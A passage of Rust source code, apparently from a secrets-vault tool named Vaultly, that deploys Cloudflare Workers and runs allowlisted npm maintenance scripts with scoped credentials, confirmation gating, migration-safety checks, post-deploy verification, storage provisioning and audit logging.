            let args = ["wrangler", "deploy", "--name", &target.project];
            ("npx", args.map(str::to_string).to_vec())
        };
        let result = self
            .run_with_secrets(
                &target.vault,
                command,
                &args,
                &RunOptions {
                    cwd: Some(&cwd),
                    timeout_ms: Some(1_800_000),
                    allowed_keys: Some(&allowed_keys),
                },
                ctx,
                "DEPLOY_RUN",
            )
            .await?;
        if result.code != 0 {
            return Err(VaultError::CommandFailed(
                format!("Worker deployment for target '{}'", target.id),
                result.code,
                failure_output_detail(&result.stdout, &result.stderr),
            ));
        }
        // The script and its hooks ran outside Vaultly's control: confirm
        // through the API that what is live matches the pinned config.
        let (verification, unverified) =
            self.verify_worker_deployment(target, started, ctx).await?;
        self.audit(
            "DEPLOY",
            &format!(
                "target={} provider=worker status=success verification={}",
                target.id,
                verification.as_str()
            ),
            ctx,
        );
        Ok(DeploymentResult {
            target: target.id.clone(),
            provider: DeploymentProvider::Worker,
            status: "success".into(),
            verification: Some(verification),
            unverified,
            environment: None,
            deployment_id: None,
            url: None,
            files: 0,
            skipped_source_maps: 0,
        })
    }

    /// Post-deploy check for an adopted Worker target (4.8): the deploy
    /// script (and any npm hook) is repository code that could deploy under
    /// another name or route, or rewrite the config after Vaultly's digest
    /// check. Re-verify the pinned config, then read (GET only) the account's
    /// Worker list, the Worker's custom domains and the routes of each
    /// declared zone, and compare with [`compare_worker_deployment`]. A
    /// contradiction fails the deploy with a `DEPLOY status=failed` audit
    /// entry; a check the token cannot read is returned (and recorded) as
    /// unverified. Legacy targets without a pinned config are not checked.
    async fn verify_worker_deployment(
        &mut self,
        target: &DeploymentTarget,
        started: chrono::DateTime<chrono::Utc>,
        ctx: &CallerContext,
    ) -> Result<(Verification, Vec<String>)> {
        let Some(config_path) = target.config_path.as_deref() else {
            return Ok((
                Verification::NotChecked,
                vec!["the target has no pinned Wrangler config to compare the live Worker with; re-adopt it with `vaultly target adopt`".into()],
            ));
        };
        let declared = match Self::verify_target_config_digest(target).and_then(|()| {
            read_declared_worker(Path::new(config_path)).map_err(VaultError::Policy)
        }) {
            Ok(declared) => declared,
            Err(e) => {
                return Err(self.worker_verification_failed(
                    target,
                    &[format!(
                        "the pinned Wrangler config changed or became unreadable during the deploy ({e})"
                    )],
                    ctx,
                ))
            }
        };
        let account = urlencode(&target.account_id);
        let mut observed = ObservedWorker::default();
        let path = format!("/accounts/{account}/workers/scripts");
        observed.scripts = self
            .cf_get_result_array(&target.vault, &path, ctx)
            .await
            .map(|items| {
                items
                    .iter()
                    .filter_map(|w| {
                        Some((
                            w.get("id")?.as_str()?.to_string(),
                            w.get("modified_on")
                                .and_then(Value::as_str)
                                .map(str::to_string),
                        ))
                    })
                    .collect()
            });
        if declared.routes.iter().any(|r| r.custom_domain) {
            let path = format!(
                "/accounts/{account}/workers/domains?service={}",
                urlencode(&target.project)
            );
            observed.custom_domains = self
                .cf_get_result_array(&target.vault, &path, ctx)
                .await
                .map(|items| {
                    items
                        .iter()
                        .filter_map(|d| {
                            Some((
                                d.get("hostname")?.as_str()?.to_string(),
                                d.get("service")?.as_str()?.to_string(),
                            ))
                        })
                        .collect()
                });
        }
        let mut zone_routes: std::collections::HashMap<String, Option<crate::deploy::LiveRoutes>> =
            std::collections::HashMap::new();
        for route in declared.routes.iter().filter(|r| !r.custom_domain) {
            let zone_id = match &route.zone_id {
                Some(id) => Some(id.clone()),
                None => {
                    self.find_route_zone(
                        &target.vault,
                        route.zone_name.as_deref(),
                        route.host(),
                        ctx,
                    )
                    .await
                }
            };
            let routes = match zone_id {
                None => None,
                Some(id) => {
                    if !zone_routes.contains_key(&id) {
                        let path = format!("/zones/{}/workers/routes", urlencode(&id));
                        let listed = self
                            .cf_get_result_array(&target.vault, &path, ctx)
                            .await
                            .map(|items| {
                                items
                                    .iter()
                                    .filter_map(|r| {
                                        Some((
                                            r.get("pattern")?.as_str()?.to_string(),
                                            r.get("script")
                                                .and_then(Value::as_str)
                                                .map(str::to_string),
                                        ))
                                    })
                                    .collect()
                            });
                        zone_routes.insert(id.clone(), listed);
                    }
                    zone_routes.get(&id).cloned().flatten()
                }
            };
            observed.zone_routes.push((route.pattern.clone(), routes));
        }
        let check = compare_worker_deployment(&target.project, &declared, &observed, started);
        if !check.mismatches.is_empty() {
            return Err(self.worker_verification_failed(target, &check.mismatches, ctx));
        }
        self.audit_required(
            "DEPLOY_VERIFY",
            &format!(
                "target={} provider=worker status={} routes={} unverified=[{}]",
                target.id,
                if check.unverified.is_empty() {
                    "verified"
                } else {
                    "partial"
                },
                declared.routes.len(),
                check.unverified.join("; ")
            ),
            ctx,
        )?;
        Ok(if check.unverified.is_empty() {
            (Verification::Confirmed, Vec::new())
        } else {
            (Verification::Partial, check.unverified)
        })
    }

    fn worker_verification_failed(
        &mut self,
        target: &DeploymentTarget,
        mismatches: &[String],
        ctx: &CallerContext,
    ) -> VaultError {
        let detail = mismatches.join("; ");
        if let Err(e) = self.audit_required(
            "DEPLOY",
            &format!(
                "target={} provider=worker status=failed reason=post_deploy_mismatch mismatches=[{detail}]",
                target.id
            ),
            ctx,
        ) {
            return e;
        }
        VaultError::Policy(format!(
            "Worker deployment for target '{}' failed post-deploy verification: {detail}. \
The deploy script ran; the owner should review the live Worker and the repository's \
deploy script and Wrangler config.",
            target.id
        ))
    }

    /// GET a fixed, read-only Cloudflare path inside an authorized deploy
    /// and return its `result` array; `None` when it cannot be read.
    async fn cf_get_result_array(
        &mut self,
        vault: &str,
        path: &str,
        ctx: &CallerContext,
    ) -> Option<Vec<Value>> {
        match self.cf_send(vault, "GET", path, None, &[], ctx).await {
            Ok(r) if (200..300).contains(&r.status) => {
                r.data.get("result").and_then(Value::as_array).cloned()
            }
            _ => None,
        }
    }

    /// Zone id for a declared route: its `zone_name`, else the longest
    /// suffix of its host (at least two labels) that is a zone in the
    /// account. `None` when it cannot be resolved.
    async fn find_route_zone(
        &mut self,
        vault: &str,
        zone_name: Option<&str>,
        host: &str,
        ctx: &CallerContext,
    ) -> Option<String> {
        let host = host.trim_start_matches("*.").trim_start_matches('*');
        let candidates: Vec<String> = match zone_name {
            Some(name) => vec![name.to_string()],
            None => {
                let labels: Vec<&str> = host.split('.').filter(|l| !l.is_empty()).collect();
                (0..labels.len().saturating_sub(1))
                    .map(|i| labels[i..].join("."))
                    .collect()
            }
        };
        for name in candidates {
            let path = format!("/zones?name={}", urlencode(&name));
            let zones = self.cf_get_result_array(vault, &path, ctx).await?;
            if let Some(id) = zones
                .iter()
                .find(|z| z.get("name").and_then(Value::as_str) == Some(name.as_str()))
                .and_then(|z| z.get("id"))
                .and_then(Value::as_str)
            {
                return Some(id.to_string());
            }
        }
        None
    }

    /// Execute an approved repository maintenance script against a registered
    /// deployment target (e.g. `migrate:apply`, `backup:d1`, `watchdog`).
    ///
    /// Security model (same guarantees as `deploy_target`, plus mutation
    /// gating):
    /// - The agent supplies only `targetId`, script NAME, and an optional
    ///   confirmation word. The command body is resolved from the
    ///   repository's own `package.json` — never from agent input — and for
    ///   agents that file must still match the digest pinned at adoption.
    /// - The script name must be in the closed [`APPROVED_TARGET_SCRIPTS`]
    ///   allowlist; anything else is `policy_denied`.
    /// - Every script, read-only or not, is gated on `Operation::Run`, which
    ///   is NOT in the default agent op set: agents get `policy_denied` until
    ///   a human grants `run` via policy file. All of them run repository
    ///   code (including npm pre/post hooks) with Cloudflare credentials.
    /// - Mutating scripts additionally require the typed confirmation word
    ///   AND pass Vaultly's own pending-migration safety verdicts (defense
    ///   in depth alongside the repository's guards): any pending
    ///   destructive-but-unguarded migration, any unclassified migration
    ///   file, any remotely applied migration without a local file, or any
    ///   failure to verify, refuses the execution fail-closed.
    /// - Cleared environment with exactly one Cloudflare authentication
    ///   method plus per-script backup keys, output scrubbing, and audit —
    ///   via `run_with_secrets`.
    pub async fn exec_target_script(
        &mut self,
        target: &DeploymentTarget,
        script_name: &str,
        confirm: Option<&str>,
        ctx: &CallerContext,
    ) -> Result<TargetExecResult> {
        target.validate().map_err(VaultError::Policy)?;
        if target.provider == DeploymentProvider::Netlify {
            // No grant or approval would help, so do not send anyone to ask.
            Self::approved_script(target, script_name)?;
        }
        Self::verify_target_config_digest(target)?;
        let scope = OperationScope::exec(target, script_name);
        let guard = self.begin_operation(ctx, scope, Purpose::Perform)?;
        let result = self
            .exec_authorized(target, script_name, confirm, ctx)
            .await;
        self.finish_operation(ctx, guard, result, |_| {
            Outcome::succeeded(Some(Verification::ExitCodeOnly))
        })
    }

    /// Describe a maintenance run for an approval request, refusing scripts
    /// outside the approved list.
    pub fn exec_scope(target: &DeploymentTarget, script_name: &str) -> Result<OperationScope> {
        Self::approved_script(target, script_name)?;
        Ok(OperationScope::exec(target, script_name))
    }

    fn approved_script(
        target: &DeploymentTarget,
        script_name: &str,
    ) -> Result<ApprovedTargetScript> {
        if target.provider == DeploymentProvider::Netlify {
            return Err(VaultError::InvalidRequest(format!(
                "'{}' is a Netlify site. The approved scripts are for Cloudflare: they run with its credentials, on its databases. A Netlify site has only preflight and deploy",
                target.id
            )));
        }
        approved_target_script(script_name).ok_or_else(|| {
            VaultError::Policy(format!(
                "Script '{}' is not an approved target maintenance script for '{}'. Approved: {}",
                script_name,
                target.id,
                APPROVED_TARGET_SCRIPTS
                    .iter()
                    .map(|s| s.name)
                    .collect::<Vec<_>>()
                    .join(", ")
            ))
        })
    }

    async fn exec_authorized(
        &mut self,
        target: &DeploymentTarget,
        script_name: &str,
        confirm: Option<&str>,
        ctx: &CallerContext,
    ) -> Result<TargetExecResult> {
        self.validate_agent_target(target, ctx)?;

        // Fail fast on unknown scripts and missing confirmations BEFORE
        // touching credentials or the network.
        let approved = Self::approved_script(target, script_name)?;
        if approved.mutating {
            if let Some(expected) = approved.confirm_word {
                if confirm != Some(expected) {
                    let msg = format!(
                        "Script '{}' mutates production. Re-run with confirm=\"{}\" to record intent.",
                        script_name, expected
                    );
                    return Err(VaultError::InvalidRequest(msg));
                }
            }
        }
        Self::verify_agent_package_pins(target, ctx)?;

        let account_id = self.cf_account_id(&target.vault)?;
        if account_id != target.account_id {
            return Err(VaultError::Policy(format!(
                "Deployment target '{}' is bound to a different Cloudflare account",
                target.id
            )));
        }
        if approved.publishes {
            // The script puts the build online without Vaultly's own upload,
            // so the same permission and the same scan apply here.
            if target.provider != DeploymentProvider::Pages {
                return Err(VaultError::InvalidRequest(format!(
                    "Script '{script_name}' publishes a Pages build, and '{}' is not a Pages target",
                    target.id
                )));
            }
            self.gate(ctx, Operation::Deploy, &target.vault)?;
            let project_dir = fs::canonicalize(&target.project_dir)?;
            let output_dir = resolve_output_dir(&project_dir, &target.output_dir)?;
            self.check_pages_build(target, &output_dir, ctx)?;
        }

        // Repository root is the server working directory (run CLI/MCP from
        // the repository root); the target directory must be inside it.
        // Humans may run their own targets from anywhere.
        let root = if Self::is_agent(ctx) {
            self.workspace()?
        } else {
            let dir = fs::canonicalize(&target.project_dir)?;
            dir.ancestors().last().map(Path::to_path_buf).unwrap_or(dir)
        };
        let script_dir = target_script_workdir(&root, Path::new(&target.project_dir), script_name)
            .map_err(VaultError::Policy)?;

        // Defense in depth for mutations: Vaultly independently refuses when
        // it can see pending destructive-but-unguarded migrations, or when it
        // cannot verify migration safety at all (fail closed).
        if approved.mutating {
            let verdicts = self
                .target_d1_verdicts(target, None, ctx)
                .await
                .map_err(|e| {
                    VaultError::Policy(format!(
                        "Cannot verify migration safety for '{}': {e}. Refusing.",
                        target.id
                    ))
                })?;
            if script_name == "migrate:apply" && verdicts.is_empty() {
                return Err(VaultError::Policy(format!(
                    "Refusing 'migrate:apply' on '{}': the Wrangler config declares no D1 binding Vaultly can verify.",
                    target.id
                )));
            }
            let mut unsafe_files = Vec::new();
            let mut errored = Vec::new();
            for db in &verdicts {
                if let Some(err) = &db.error {
                    errored.push(format!("{}: {}", db.database_name, err));
                }
                if !db.unclassified.is_empty() {
                    errored.push(format!(
                        "{}: migration files not selected by the migrations pattern [{}]",
                        db.database_name,
                        db.unclassified.join(", ")
                    ));
                }
                if !db.applied_without_local_file.is_empty() {
                    errored.push(format!(
                        "{}: applied remotely but missing locally [{}]",
                        db.database_name,
                        db.applied_without_local_file.join(", ")
                    ));
                }
                for v in &db.verdicts {
                    if !v.safe {
                        unsafe_files.push(v.file.clone());
                    }
                }
            }
            if !unsafe_files.is_empty() || !errored.is_empty() {
                return Err(VaultError::Policy(format!(
                    "Refusing '{}' on '{}': unsafe pending migrations [{}]; unverifiable databases [{}].",
                    script_name,
                    target.id,
                    unsafe_files.join(", "),
                    errored.join("; ")
                )));
            }
        }

        let mut allowed = self.cf_subprocess_auth_keys(target, ctx)?;
        for key in target_exec_allowed_keys_for(script_name) {
            if !allowed.contains(&key) {
                allowed.push(key);
            }
        }
        self.audit(
            "EXEC_SCRIPTS",
            &format!(
                "target={} script={} npm=[{}]",
                target.id,
                script_name,
                resolved_npm_scripts(&script_dir, script_name)
                    .unwrap_or_default()
                    .join(",")
            ),
            ctx,
        );
        let script_dir_str = script_dir.to_string_lossy().to_string();
        self.spend_approval(ctx)?;
        let result = self
            .run_with_secrets(
                &target.vault,
                "npm",
                &npm_run_args(script_name),
                &RunOptions {
                    cwd: Some(script_dir_str.as_str()),
                    timeout_ms: Some(1_800_000),
                    allowed_keys: Some(&allowed),
                },
                ctx,
                "EXEC_RUN",
            )
            .await?;
        if result.code != 0 {
            return Err(VaultError::CommandFailed(
                format!(
                    "Target maintenance script '{script_name}' for '{}'",
                    target.id
                ),
                result.code,
                failure_output_detail(&result.stdout, &result.stderr),
            ));
        }
        self.audit(
            "EXEC",
            &format!("target={} script={} status=success", target.id, script_name),
            ctx,
        );
        Ok(TargetExecResult {
            target: target.id.clone(),
            script: script_name.to_string(),
            status: "success".into(),
            code: 0,
            injected_keys: result.secrets_injected,
            scrubbed: result.scrubbed,
        })
    }

    /// The Wrangler config Vaultly's own checks read: the digest-pinned
    /// adopted config when recorded, else the directory's default config.
    fn target_config_path(target: &DeploymentTarget) -> Option<PathBuf> {
        match &target.config_path {
            Some(path) => Some(PathBuf::from(path)),
            None => Self::default_wrangler_config(&target.project_dir),
        }
    }

    /// Inspect every D1 database bound by the target's Wrangler config, in
    /// the top level and every `env.<name>` section: remote applied
    /// migrations vs local files, with safety verdicts. Per-database failures
    /// (including bindings without a database id) are captured in
    /// `D1Preflight.error`; an unreadable config fails the whole check
    /// (fail closed).
    ///
    /// For agents, the migrations must be below `root`, or else the workspace.
    async fn target_d1_verdicts(
        &mut self,
        target: &DeploymentTarget,
        root: Option<&Path>,
        ctx: &CallerContext,
    ) -> Result<Vec<D1Preflight>> {
        let target_dir = PathBuf::from(&target.project_dir);
        let config_path = Self::target_config_path(target).ok_or_else(|| {
            VaultError::Policy(format!(
                "No single default Wrangler config found in target directory '{}'",
                target.project_dir
            ))
        })?;
        let bindings = wrangler_d1_bindings(&config_path).map_err(VaultError::Policy)?;
        let config_dir = config_path
            .parent()
            .map(Path::to_path_buf)
            .unwrap_or_else(|| target_dir.clone());
        let mut out: Vec<D1Preflight> = Vec::new();
        let mut seen = std::collections::HashSet::new();
        for binding in bindings {
            let key = (
                binding.database_id.clone(),
                binding.migrations_dir.clone(),
                binding.migrations_pattern.clone(),
                binding.migrations_table.clone(),
            );
            if !binding.database_id.is_empty() && !seen.insert(key) {
                continue;
            }
            out.push(
                self.d1_binding_verdict(target, &binding, &config_dir, root, ctx)
                    .await,
            );
        }
        Ok(out)
    }

    async fn d1_binding_verdict(
        &mut self,
        target: &DeploymentTarget,
        binding: &crate::deploy::D1Binding,
        config_dir: &Path,
        root: Option<&Path>,
        ctx: &CallerContext,
    ) -> D1Preflight {
        let table = binding
            .migrations_table
            .as_deref()
            .unwrap_or(DEFAULT_MIGRATIONS_TABLE);
        let blank = |error: String| D1Preflight {
            database_name: binding.database_name.clone(),
            database_id: binding.database_id.clone(),
            env: binding.env.clone(),
            applied: 0,
            pending: Vec::new(),
            verdicts: Vec::new(),
            unclassified: Vec::new(),
            applied_without_local_file: Vec::new(),
            accepted_without_local_file: Vec::new(),
            migrations_table: table.to_string(),
            error: Some(error),
        };
        if binding.database_id.is_empty() {
            return blank(format!(
                "binding '{}' has no database_id (provisioned by Wrangler); its migrations cannot be verified",
                binding.binding
            ));
        }
        if Self::is_placeholder_d1_id(&binding.database_id) {
            return blank("the database does not exist yet (its id is a placeholder)".into());
        }
        // 1. Local migration files, confined to `root` for agents.
        let migrations_dir = binding.migrations_dir.as_deref().unwrap_or("migrations");
        let dir = config_dir.join(migrations_dir);
        if Self::is_agent(ctx) {
            let contained = root
                .map(Path::to_path_buf)
                .or_else(|| self.workspace().ok())
                .zip(fs::canonicalize(&dir).ok())
                .is_some_and(|(root, dir)| dir.starts_with(root));
            if !contained {
                return blank(format!(
                    "migrations_dir '{migrations_dir}' does not resolve inside the current workspace"
                ));
            }
        }
        let listing = match list_migration_files(&dir, binding.migrations_pattern.as_deref()) {
            Ok(listing) => listing,
            Err(e) => return blank(e),
        };
        // 2. Verify the database exists in the bound account.
        let db_path = format!("/d1/database/{}", urlencode(&binding.database_id));
        match self
            .cloudflare_account_api(&target.vault, "GET", &db_path, None, ctx)
            .await
        {
            Ok(r) if (200..300).contains(&r.status) => {}
            Ok(r) => {
                return blank(format!(
                    "database lookup failed: {}",
                    Self::cf_failure_detail(&db_path, r.status, &r.data)
                ));
            }
            Err(e) => return blank(format!("database lookup failed: {e}")),
        }
        // 3. Remote applied migrations (missing table = fresh database).
        let query_path = format!("/d1/database/{}/query", urlencode(&binding.database_id));
        let applied = match self
            .cloudflare_account_api_as(
                &target.vault,
                "POST",
                &query_path,
                Some(serde_json::json!({"sql": d1_migration_query_sql(table)})),
                // A read-only migrations query inside preflight.
                CfUse::Pipeline,
                ctx,
            )
            .await
        {
            Ok(r) => match parse_d1_migration_query(&r.data, table) {
                Ok(names) => names,
                Err(e) => return blank(format!("migration query failed: {e}")),
            },
            Err(e) => return blank(format!("migration query failed: {e}")),
        };
        // 4. Diff + safety verdicts (pending files only).
        let local_files = listing.files;
        let pending = pending_migrations(&local_files, &applied);
        let (accepted_without_local_file, applied_without_local_file) = applied
            .iter()
            .filter(|name| !local_files.contains(name))
            .cloned()
            .partition(|name| {
                target
                    .accepted_migrations
                    .iter()
                    .any(|accepted| accepted.covers(&binding.database_id, table, name))
            });
        let mut verdicts = Vec::new();
        for file in &pending {
            let sql = match fs::read_to_string(dir.join(file)) {
                Ok(sql) => sql,
                Err(e) => {
                    return blank(format!("cannot read migration '{file}': {e}"));
                }
            };
            verdicts.push(migration_safety_verdict(file, &sql));
        }
        D1Preflight {
            database_name: binding.database_name.clone(),
            database_id: binding.database_id.clone(),
            env: binding.env.clone(),
            applied: applied.len(),
            pending,
            verdicts,
            unclassified: listing.unclassified,
            applied_without_local_file,
            accepted_without_local_file,
            migrations_table: table.to_string(),
            error: None,
        }
    }

    /// Default Wrangler config in a project directory: exactly one of
    /// wrangler.json/jsonc/toml. Anything else (zero, several) means a
    /// legacy layout where storage bootstrap stays out of the way.
    fn default_wrangler_config(project_dir: &str) -> Option<PathBuf> {
        let dir = Path::new(project_dir);
        let configs: Vec<PathBuf> = DEFAULT_WRANGLER_CONFIGS
            .iter()
            .map(|name| dir.join(name))
            .filter(|path| path.is_file())
            .collect();
        if configs.len() == 1 {
            configs.into_iter().next()
        } else {
            None
        }
    }

    /// Reject a Wrangler config that changed after adoption. Legacy targets
    /// without a recorded digest keep their prior behavior.
    fn verify_target_config_digest(target: &DeploymentTarget) -> Result<()> {
        let (Some(path), Some(expected)) = (&target.config_path, &target.config_digest) else {
            return Ok(());
        };
        let path = Path::new(path);
        let bytes = fs::read(path).map_err(|e| {
            VaultError::Policy(format!(
                "recorded {} '{}' is unreadable: {e}",
                target.provider.config_name(),
                path.display()
            ))
        })?;
        let actual = blake3::hash(&bytes).to_hex().to_string();
        if actual != *expected {
            return Err(VaultError::Policy(format!(
                "{} '{}' changed since adoption; re-adopt the target",
                target.provider.config_name(),
                path.display()
            )));
        }
        if target.provider == DeploymentProvider::Netlify {
            return Ok(());
        }
        check_config_account(path, &target.account_id).map_err(VaultError::Policy)
    }

    /// Whether a D1 `database_id` is an explicit provisioning placeholder.
    fn is_placeholder_d1_id(id: &str) -> bool {
        id.starts_with("00000000-") || id.eq_ignore_ascii_case("placeholder")
    }

    /// Look a D1 database up by exact name, paging through the account's
    /// databases with Cloudflare's name filter. Returns its uuid.
    async fn find_d1_by_name(
        &mut self,
        target: &DeploymentTarget,
        name: &str,
        ctx: &CallerContext,
    ) -> Result<Option<String>> {
        let listed = self
            .cloudflare_list_all(
                &target.vault,
                &format!(
                    "/accounts/{}/d1/database?name={}",
                    urlencode(&target.account_id),
                    urlencode(name)
                ),
                100,
                ctx,
            )
            .await?;
        if listed.truncated {
            return Err(VaultError::CloudflareResponse(
                "D1 discovery returned more pages than Vaultly reads; refusing to create a possibly existing database".into(),
            ));
        }
        Ok(listed.items.iter().find_map(|db| {
            (db.get("name").and_then(Value::as_str) == Some(name))
                .then(|| db.get("uuid").and_then(Value::as_str).map(str::to_string))
                .flatten()
        }))
    }

    /// Ensure the D1 databases and R2 buckets declared in the target's own
    /// Wrangler config exist in the target's account.
    ///
    /// Target-bound provisioning guarantees (same as Pages first-boot):
    /// - Only names declared in the repository's own config, only in the
    ///   vault-bound account. No arbitrary names, no arbitrary accounts.
    /// - A binding with a real `database_id` is verified by id: it must exist
    ///   in the account under the configured name, or deploy fails closed.
    ///   Nothing is ever created over a real id.
    /// - Creation (or reuse by name) happens only for an explicit
    ///   placeholder `database_id` on a target adopted with `allowCreate`;
    ///   missing R2 buckets are created only for such targets too.
    /// - `remote: true` R2 references are never created (owned elsewhere).
    /// - New D1 ids are patched back into the same config file and the
    ///   target's config digest is refreshed, so later preflight, exec and
    ///   deploy keep pointing at the account's database.
    /// - Every creation is audited; API outputs are scrubbed; only names
    ///   (never values) reach results or errors.
    async fn bootstrap_target_storage(
        &mut self,
        target: &DeploymentTarget,
        ctx: &CallerContext,
    ) -> Result<Option<String>> {
        let Some(config_path) = Self::target_config_path(target) else {
            return Ok(None);
        };
        if target.config_path.is_none() && target.provider != DeploymentProvider::Worker {
            // Legacy Pages targets keep their prior behavior untouched.
            if Self::default_wrangler_config(&target.project_dir).is_none() {
                return Ok(None);
            }
        }
        let d1: Vec<_> = wrangler_d1_bindings(&config_path)
            .map_err(VaultError::Policy)?
            .into_iter()
            // `wrangler deploy` without --env binds the top level only;
            // id-less or name-less bindings are provisioned by Wrangler.
            .filter(|b| b.env.is_none() && !b.database_id.is_empty() && !b.database_name.is_empty())
            .collect();
        let r2 = wrangler_r2_bindings(&config_path).map_err(VaultError::Policy)?;
        let mut wanted: Vec<(String, Option<String>)> = Vec::new();
        for bucket in &r2 {
            if bucket.remote || bucket.bucket_name.is_empty() {
                continue;
            }
            if let Some(j) = &bucket.jurisdiction {
                if !R2_JURISDICTIONS.contains(&j.as_str()) {
                    return Err(VaultError::Policy(format!(
                        "R2 binding '{}' uses unrecognized jurisdiction '{}'",
                        bucket.binding, j
                    )));
                }
            }
            let jurisdiction = bucket.jurisdiction.clone().filter(|j| j != "default");
            for name in [&bucket.bucket_name]
                .into_iter()
                .chain(bucket.preview_bucket_name.as_ref())
            {
                let entry = (name.clone(), jurisdiction.clone());
                if !wanted.contains(&entry) {
                    wanted.push(entry);
                }
            }
        }
        if d1.is_empty() && wanted.is_empty() {
            return Ok(None);
        }
        let _provision_guard = PROVISION_LOCK.lock().await;
        let _cross_process_lock = acquire_provision_lock(&self.store).await?;

        // ── D1 ──
        let format = ConfigFormat::of(&config_path);
        let mut raw: Option<String> = None;
        let mut digest = None;
        for binding in &d1 {
            if !Self::is_placeholder_d1_id(&binding.database_id) {
                // A real id: Wrangler binds by id, so verify exactly that.
                let path = format!("/d1/database/{}", path_segment(&binding.database_id)?);
                let found = self
                    .cloudflare_account_api(&target.vault, "GET", &path, None, ctx)
                    .await?;
                match found.status {
                    200..=299 => {
                        let remote_name = found
                            .data
                            .get("result")
                            .and_then(|r| r.get("name"))
                            .and_then(Value::as_str)
                            .unwrap_or_default();
                        if remote_name != binding.database_name {
                            return Err(VaultError::Policy(format!(
                                "D1 binding '{}': database_id belongs to database '{}', not '{}'; refusing to deploy until the config is corrected",
                                binding.binding, remote_name, binding.database_name
                            )));
                        }
                    }
                    404 => {
                        return Err(VaultError::Policy(format!(
                            "D1 binding '{}': database_id for '{}' does not exist in the target account; refusing to create a replacement (only placeholder ids are provisioned)",
                            binding.binding, binding.database_name
                        )));
                    }
                    status => {
                        return Err(VaultError::CloudflareResponse(format!(
                            "D1 lookup failed: {}",
                            Self::cf_failure_detail(&path, status, &found.data)
                        )));
                    }
                }
                continue;
            }
            if !target.allow_create {
                return Err(VaultError::Policy(format!(
                    "D1 binding '{}' has a placeholder database_id, but target '{}' was not adopted with allowCreate; re-adopt with --create (MCP: allowCreate) or set the real id",
                    binding.binding, target.id
                )));
            }
            let (uuid, action) = match self
                .find_d1_by_name(target, &binding.database_name, ctx)
                .await?
            {
                Some(uuid) => (uuid, "D1_REUSED"),
                None => {
                    let created = self
                        .cloudflare_account_api_as(
                            &target.vault,
                            "POST",
                            "/d1/database",
                            Some(serde_json::json!({ "name": binding.database_name })),
                            CfUse::Pipeline,
                            ctx,
                        )
                        .await?;
                    if !(200..300).contains(&created.status) {
                        return Err(VaultError::CloudflareResponse(format!(
                            "D1 creation failed: {}",
                            Self::cf_failure_detail("/d1/database", created.status, &created.data)
                        )));
                    }
                    let uuid = created
                        .data
                        .get("result")
                        .and_then(|r| r.get("uuid"))
                        .and_then(Value::as_str)
                        .ok_or_else(|| {
                            VaultError::CloudflareResponse(format!(
                                "D1 '{}' creation returned no database id; create it manually and set database_id",
                                binding.database_name
                            ))
                        })?;
                    (uuid.to_string(), "D1_CREATED")
                }
            };
            let text = match raw.take() {
                Some(text) => text,
                None => fs::read_to_string(&config_path)?,
            };
            raw = Some(
                patch_d1_database_id(&text, format, &binding.database_name, &uuid)
                    .map_err(VaultError::Policy)?,
            );
            self.audit(
                action,
                &format!("database={} target={}", binding.database_name, target.id),
                ctx,
            );
        }
        if let Some(text) = raw {
            atomic_write_text(&config_path, &text)?;
            digest = self.refresh_target_config_digest(target, &config_path, ctx)?;
        }

        // ── R2 ──
        for (name, jurisdiction) in &wanted {
            let headers: Vec<(&str, String)> = jurisdiction
                .iter()
                .map(|j| ("cf-r2-jurisdiction", j.clone()))
                .collect();
            let path = format!(
                "/accounts/{}/r2/buckets/{}",
                urlencode(&target.account_id),
                path_segment(name)?
            );
            let found = self
                .cloudflare_api_with_headers(
                    &target.vault,
                    "GET",
                    &path,
                    None,
                    &headers,
                    CfUse::Pipeline,
                    ctx,
                )
                .await?;
            match found.status {
                200..=299 => continue,
                404 => {}
                status => {
                    return Err(VaultError::CloudflareResponse(format!(
                        "R2 lookup failed: {}",
                        Self::cf_failure_detail(&path, status, &found.data)
                    )));
                }
            }
            if !target.allow_create {
                return Err(VaultError::Policy(format!(
                    "R2 bucket '{}' does not exist and target '{}' was not adopted with allowCreate; create it or re-adopt with --create (MCP: allowCreate)",
                    name, target.id
                )));
            }
            let create_path = format!("/accounts/{}/r2/buckets", urlencode(&target.account_id));
            let created = self
                .cloudflare_api_with_headers(
                    &target.vault,
                    "POST",
                    &create_path,
                    Some(serde_json::json!({ "name": name })),
                    &headers,
                    CfUse::Pipeline,
                    ctx,
                )
                .await?;
            if !(200..300).contains(&created.status) {
                return Err(VaultError::CloudflareResponse(format!(
                    "R2 bucket creation failed: {}",
                    Self::cf_failure_detail(&create_path, created.status, &created.data)
                )));
            }
            self.audit(
                "R2_CREATED",
                &format!(
                    "bucket={} jurisdiction={} target={}",
                    name,
                    jurisdiction.as_deref().unwrap_or("default"),
                    target.id
                ),
                ctx,
            );
        }
        Ok(digest)
    }

    /// After Vaultly's own provisioning patch, record the new config digest
    /// for the target (the provision lock is held by the caller), so later
    /// deploy, preflight and exec do not fail with a stale digest.
    fn refresh_target_config_digest(
        &mut self,
        target: &DeploymentTarget,
        config_path: &Path,
        ctx: &CallerContext,
    ) -> Result<Option<String>> {
        if target.config_digest.is_none() {
            return Ok(None);
        }
        let digest = blake3::hash(&fs::read(config_path)?).to_hex().to_string();
        let mut targets = self.store.load_deployment_targets()?;
        let mut changed = false;
        for registered in targets.iter_mut() {
            if registered.id == target.id
                && registered.config_path == target.config_path
                && registered.config_digest == target.config_digest
            {
                registered.config_digest = Some(digest.clone());
                changed = true;
            }
        }
        if changed {
            self.store.save_deployment_targets(&targets)?;
            self.audit(
                "TARGET_CONFIG_DIGEST",
                &format!("target={} reason=d1_provisioning_patch", target.id),
                ctx,
            );
        }
        Ok(Some(digest))
    }

    /// Discover and idempotently register a deployment target from a local
    /// Wrangler config. The agent supplies only the selected Vaultly vault and
    /// local config path; account identity comes from the vault and the
    /// Cloudflare resource must already exist in that account (or the caller
    /// opts into provisioning with `allow_create`).
    ///
    /// Re-adopting a registered target refreshes its config path and digest,
    /// compatibility settings and `allow_create`. Only a human re-adoption
    /// re-pins package.json/.npmrc/lockfile; an agent re-adoption keeps the
    /// existing pins and is refused when they drifted.
    pub async fn adopt_deployment_target(
        &mut self,
        vault_name: &str,
        config_path: &Path,
        ctx: &CallerContext,
        allow_create: bool,
    ) -> Result<DeploymentTarget> {
        self.op(ctx, Operation::Deploy, vault_name)?;
        if netlify::is_netlify_config(config_path) {
            return self
                .adopt_netlify_site(vault_name, config_path, allow_create, ctx)
                .await;
        }
        let account_id = self.cf_account_id(vault_name)?;
        let workspace = self.workspace()?;
        let config_path = &workspace.join(config_path);
        let spec = discover_deployment_spec(config_path, &workspace).map_err(VaultError::Policy)?;
